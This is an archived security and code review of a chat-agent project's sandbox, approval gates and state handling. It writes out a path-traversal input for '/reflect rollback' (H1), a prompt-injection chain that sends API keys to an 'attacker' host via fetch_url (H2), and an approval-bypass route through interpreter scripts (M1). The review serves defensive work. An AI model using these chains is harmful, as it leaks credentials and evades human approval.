# 代码评审发现存档 — 2026-12（jonyang/review-minipibot 分支评审）

> 状态：H1/H2 已修复（047cdf4，合并 6f93b2a）；M1–M8、L1–L13 为**已知未修**，修复时按本档核对。原 fix-log 的修复过程以 git history 为准，不再保留。

All findings are now verified. Here is the full review.

---

# MiniPiBot `src/` (+ `tools/`) Code Review

**Scope & method.** 174 files (~49K lines) in `src/`, plus the root `tools/` (~12K lines) where the security-critical modules actually live (bash whitelist, sandbox, risk classifier, shell launcher, script approval, media confinement — per AGENTS.md's own layout). I personally deep-reviewed the security core end-to-end; three sweep agents covered `src/ops/`, `src/chat/` breadth, and `src/infra|config|cli|channel`. Every high/medium finding below was re-verified by me against the source (tracing the full call chain), not taken on the agents' word.

## What held up (explicitly checked, no findings)

The security engineering is genuinely strong in the places you'd expect it to be: **bwrap sandbox** (four-layer mount order with mask-last, realpath+blacklist+nesting validation, per-segment `lstat` symlink rejection, fail-closed scan caps, `probeBwrap` actual smoke test); **SSRF layer** (`resolve→validate-all-IPs→pin-address` in the request `lookup` callback, redirects re-validated per hop, no `fetchImpl` in production); **gateway middleware** (hashed constant-time Bearer, Host-header rebinding guard, non-loopback-no-token fail-closed, port-conflict rollback, empty-skill-list = full deny, symlink-proof SKILL.md reads); **tool-invocation funnel** (checkpoint → audit → authorize → CAS dispatch → re-check, three forced persistence boundaries); **MCP guard armed-retry** (digest-bound exact-args replay, sync CAS against double-dispatch); **script scope-release** (exact normalized text, modified scripts re-card); **media confinement** (`att:`/`media:`/`latest` refs only, per-segment symlink checks, ownership tables); trust-tier injection single point. No cross-subject data leak or approval-scope bypass was substantiated anywhere.

## Findings

### High

**H1. `/reflect rollback <id>` — path traversal in `readArchived` reaches gate-bypassing arbitrary execution**
`src/ops/self-repair-install.ts:349-356`, chain: `src/chat/self-repair/repair.ts:145` → `src/chat/self-repair/verify.ts:277-283` → `self-repair-install.ts:280` → `rollbackTransaction` (`:295-346`).
`repairId` comes raw from the chat message and is interpolated into `path.join(stateDir, "self-repair", "history", \`${repairId}.json\`)` with no format validation (contrast `readHistory` in `self-repair-store.ts`, which safely readdir-matches). With self-repair enabled and no active transaction, `/reflect rollback ../../tmp/wecom-attachments/<uuid>/payload` (a `.json`-named attachment lands as `payload.json` there) loads an attacker-crafted `RepairTransaction`, which then executes host-side with **no gate chain, no approval, no hard-deny scan**: `resetTo` runs `git reset --hard` in the crafted `repoDir`, `copyAndAtomicReplace(target.backupBinary, executable)` overwrites any file, and `target.rollbackCommand` runs arbitrary argv via `hostExec`. This breaks the project's own invariant that host fixed slash commands are safe by construction. Requires `MINIPIBOT_SELF_REPAIR=1` (default off) + an admin chat, but that's the same trust level prompt injection already reaches.
**Fix:** reject any `repairId` not matching `^[A-Za-z0-9-]{1,64}$` before the join (or resolve and verify containment under the history dir).

**H2. `models.json` (plaintext provider API keys) is missing from the default sensitive-pattern list**
`tools/guard-defaults.ts:29-31` (`COMMON_SENSITIVE`); exposed via `tools/bash.ts:299` (read-only layer runs after the sensitive check) with `cwd: stateDir` (`src/chat/assembly.ts:146-152, 411-424`), and via `tools/coding-exec.ts:87-93, 136`.
`deploy/models.example.json:8` documents literal `apiKey` entries. `cat models.json` is classified read-only and runs **approval-free** in admin/operator sessions (the all-users tool disables read-only, so exposure is the privileged tier) and in coding sub-sessions. Keys flow verbatim into model context (bash results aren't redacted), and admin sessions also hold `fetch_url` — a prompt-injected page can chain `cat models.json` → `fetch_url http://attacker/?k=<key>` (public IP passes SSRF; URL limit 4096 is plenty). `.pi/auth.json` is covered by `"auth.json"`; `models.json` simply isn't.
**Fix:** add `models.json` (and the SDK cache `models-store.json`) to `COMMON_SENSITIVE`; tests already exist for the sensitive layer — pin this regression.

### Medium

**M1. Risk classifier is blind to interpreter programs — misleading cards and envelope auto-allow of arbitrary code**
`tools/risk.ts:216-233` (`WRITE/DELETE/NETWORK/SYSTEM/SHELL_EXEC` sets lack `python`, `node`, `perl`, `ruby`, `php`, `awk`, `make`), consumed at `:366-420`, card badge `:613-618`, `/approve all` exclusion `src/chat/approval.ts:506`, plan validation `src/chat/assembly.ts:370-376`, envelope gate `src/chat/approval-envelope.ts:120`.
`python -c '<anything>'` assesses as **low / read / reversible** and shows "低风险 · 可逆" on the approval card. Worse: a plan listing `python run.py` passes validation, the model writes `run.py` in-session (workspace writes need no approval), and the envelope auto-allows it — arbitrary code execution under an innocuous-looking plan.
**Fix:** classify interpreters/build-runners as at least `process/medium` (high when `-e`/`-c`/`-p`/`exec` input flags are present), mirroring the `bash -c` treatment.

**M2. Answered clarifications permanently exhaust the per-chat capacity (32)**
`src/chat/task-interaction.ts:127-134` (`pruneExpired` never removes `accepted`/`unconfirmed`/`dispatching`), `:219` (`replyClarification` sets `accepted`), `:171` (capacity check). `beginDispatch`/`finishDispatch` — the only transitions out of `accepted` — have **no production callers** (grep-verified). Every answered question leaves a permanent record persisted in `tool-interactions/<chat>.json`; after 32 answers the claude engine's `ask_user` silently degrades to `fallback` (proceeds on assumptions) and the pi `clarify` tool returns "上限" — across restarts, forever.
**Fix:** prune `accepted`/`unconfirmed` once `expiresAt + grace` passes, or transition engine-path answers to `completed` when the waiter resolves.

**M3. Task-panel due scanner: push-before-persist and lock-free whole-doc overwrite**
`src/chat/task-panel.ts:362-406` — mutates `firedAt`/status in an in-memory copy, `await`s the push (real websocket send, `:383`/`:393`), writes the doc only at `:402-404`, contradicting the "先写后推…重复到期 0 重放" comment at `:334-335`/`:369` and bypassing the `expectedRevision` CAS that `TaskPanelStore.mutate` uses.
Crash (OOM is the documented Pi risk) between push and write → the next sweep re-fires the same reminder/transition. A user completing a task while the scanner is mid-push → the scanner's stale whole-doc write resurrects it.
**Fix:** persist `firedAt`/transition before any push; at write time re-read and re-apply the due mutation (or write per-task patches) instead of dumping the stale doc.

**M4. `/schedule` natural-language router hijacks ordinary conversation**
`src/ops/workflow-scheduler.ts:210-212` — the `explicit` regex (`请|帮我|提醒我` … `每天/每周/…`) bypasses the "does it actually parse as a schedule?" fallback that the `natural` branch has.
"请问每天几点日出？" from a group member or non-admin returns "请在管理员单聊中设置定时任务。" **instead of routing the question to the chat model**; an admin gets the "请写明频率…" nudge. Common traffic is misrouted.
**Fix:** apply the `parseScheduleRequest` check to the `explicit` branch too (treat it as a hint only when parsing succeeds).

**M5. `job run --notify` exits before returning — failures swallowed, `--json` emits nothing**
`src/cli/commands/config.ts:182-185` — `process.exit(EXIT.ok)` in the `finally` fires before the `return { summary }` (`:181`) is delivered, and before any `--json` envelope is printed; an exception from `runTurn`/push is silenced with exit code 0. Violates the "`--json` stdout 恒为合法 JSON" contract and reports success for failed runs.
**Fix:** print the outcome (and error path) first, then exit with the correct code after output is flushed.

**M6. `ask` flag values leak into the prompt**
`src/cli/commands/chat.ts:295` — the prompt is built from `ctx.args.filter(a => !a.startsWith("-"))` **before** flag parsing, so `minipibot ask --session ops --timeout 300 "如何重启服务"` sends `"ops 300 如何重启服务"` — and with `--session` the contaminated turn is persisted into the named session transcript.
**Fix:** parse flags (consuming their values) first, then join the remaining positionals.

**M7. Workflow retry feature is dead — `retryable` hardcoded `false`**
`src/ops/cronjob-manage.ts:654` (also `:376`, `:566`) — every failure settlement hardcodes `retryable: false`, even for `TaskResultError("source-unavailable")` with `effects: "none"`, while `WorkflowRunStore.requestRetry` (`workflow-runs.ts:426`) requires `retryable === true`. `cronjob_manage {op:"request_retry"}` always refuses with the misleading "有部分副作用或证据不足" message; the whole RQ-02 retry machinery (retry runs, retry-phase delivery, official-run statistics) is unreachable.
**Fix:** compute `retryable` from the runner's failure classification (e.g. `source-unavailable` + exit confirmed + no message submitted → true).

**M8. Legacy scheduler writes `scheduled-workflows.json` without fsync or the lock its sibling writer uses**
`src/ops/workflow-scheduler.ts:193-197` uses `writeJsonAtomic` (rename only, no lock), while `WorkflowRunStore.mutate` (`workflow-runs.ts:120-125`) writes the same file under `acquireExclusiveLock` + `writeJsonDurable` (fsync file+dir). On the Pi, power loss is the documented #1 failure source: an enabled job or a `tick`-advanced `nextAt` can be silently lost/reverted right after the blip (→ vanished task or one duplicate run).
**Fix:** route legacy `jobs` writes through the same locked durable path.

### Low

1. **`/task run --skill <name>` unvalidated name → path join** — `src/chat/task-workorder.ts:249-260`: `\S+` allows `../` segments; reads `<stateDir>/../<anywhere>/SKILL.md` and feeds its phases into the approval card and, once approved, execution. Admin/operator only, SKILL.md-named files only, but the rest of the codebase enforces `SKILL_NAME_RE` — this spot doesn't. **Fix:** validate against `^[a-z0-9][a-z0-9-]{0,39}$/`.
2. **`parseCommandSegments` shreds `2>&1` on the bare `&`** — `tools/risk.ts:77-83`: a top-level single `&` triggers `flush()`, splitting `npm test 2>&1` into `npm test 2>` / `1`; the comment claiming "2>&1 已在段内处理" is false for the segment scanner (only `parseSegment`'s inner tokenizer handles it). Direction is fail-closed, but envelope/rule auto-allow never matches commands containing `2>&1` and risk attribution is corrupted. **Fix:** peek at the preceding token and treat `&` as part of an fd-copy instead of flushing.
3. **Session-index flush wedges on a leftover `.tmp`, then blocks all chats** — `src/chat/session-index.ts:159, 166`: fixed-name `.tmp` with `wx` (EEXIST forever after a crash mid-flush) and `break` aborts the whole loop, so no other chat's index ever flushes again until manual deletion. **Fix:** unique tmp name (as `skill-versions.ts` does) + `continue` instead of `break`.
4. **Delegate records persist raw, unredacted task text indefinitely** — `src/chat/delegate-tasks.ts:69-72` (`sha256Short` returns `"0-<len>-<first 40 chars>"`, not a hash), `:176-179` (stores raw `taskDigest`/`workspace`), no retention sweep. Model-authored task text (paths, env values, occasionally secrets) sits in `<stateDir>/delegates/<chat>.json` forever. **Fix:** `redactText` before persisting, store a real digest, add a retention sweep.
5. **Coding-task `running`/`paused` records are never pruned** — `src/chat/coding-task-store.ts:421-429` (prune counts only `endedAt`), `:568-583` (retire skips running/paused regardless of age), `:471-478` (`list` is a full-dir JSON.parse). Crash-orphaned delegations accumulate unboundedly and slow every task command. **Fix:** include stale `running`/`paused` (by `updatedAt`) in retention.
6. **`serve.ts` trust/memory maps grow without bound** — `src/ops/serve.ts:295-310`: `lastTrust` and `memoryAdminFor` caches are never evicted on session TTL disposal (only `/clear` resets them); each memory-enabled chat pins a `MemoryStore` in RAM for process lifetime — slow RSS creep against the 350/450MB systemd guard. **Fix:** evict both entries in the router's session-dispose path.
7. **win32 PATH lookup never probes the exact name when it already has an extension** — `src/infra/platform.ts:186-199`: bare `"codex.exe"` only tries `codex.exe.COM/.EXE/…` per PATH dir, never `codex.exe` itself; operator-configured `acp.engines`/hook commands resolve as "PATH 上找不到" on valid installs. **Fix:** test the exact `<dir>/<name>` candidate first when `extOf(name)` is nonempty.
8. **`models.review` missing from `OPERATOR_SCHEMA`** — `src/config/runtime-config.ts:321`: unlike `vision`/`imageGen`/`fallback` (ROLE_KEY, fail-closed), a malformed `models.review` passes validation and silently disappears (fail-open), contradicting the documented schema regime. **Fix:** add `review: ROLE_KEY`.
9. **`logs --follow --json` writes raw log lines to stdout after the JSON envelope** — `src/cli/commands/service.ts:138-159`. **Fix:** route follow output to stderr in `--json` mode.
10. **win32 workspace lock is unrecoverable after a crash** — `src/infra/workspaces.ts:141-150`: `processAlive` is unconditionally `true` on win32, so a hard-crashed coding turn leaves the lock permanently "held" with an error that doesn't reveal the lock path. **Fix:** pid-identity liveness or an age cutoff; include the lock path in the message.
11. **`workspaces.json` written non-atomically** — `src/cli/commands/config.ts:368`: plain `writeFileSync`, unlike every other config writer; a crash mid-write truncates it and breaks `workspace` commands until manual repair. **Fix:** `writeJsonAtomic`.
12. **`parseSaveRequest` drops the third and later words of save instructions** — `src/channel/attachments.ts:187`: `rest.split(/\s+/, 2)` caps the result at two entries, so "保存 日记 保留 表格" silently loses "表格". **Fix:** split without the limit and take `dirPart = parts[0]`, `extra = parts.slice(1).join(" ")`.
13. **MCP guard in-flight slot can leak** — `src/chat/mcp-assembly.ts:491-500`/`:546-549`: the per-server concurrency slot is only released by the matching `tool_result`; a dropped result (aborted turn) leaks a slot until session disposal — after `maxInFlight` leaks the server reports `busy` for the session's remaining life. **Fix:** release slots on turn-end/detach as well.

**Nits (docs/hygiene):** AGENTS.md says sandbox "always" grants persist to `<stateDir>/sandbox-grants.json`, but they live in `config.json`'s `sandbox` section (legacy file is migration-only; `tools/risk.ts:274` covers both names, and `config.json` is covered via the generic carrier rule — doc drift only). `classifyCommand` checks shell metacharacters before the length cap (`tools/bash.ts:291-292`) — harmless ordering quirk.

---

**Priority order if you fix only a few:** H1 (one-line format validation), H2 (one-line list addition — both are cheap and close real credential/execution exposure), then M1 + M3 + M2 (the three that degrade security signals or state correctness over time), then the CLI pair M5/M6.
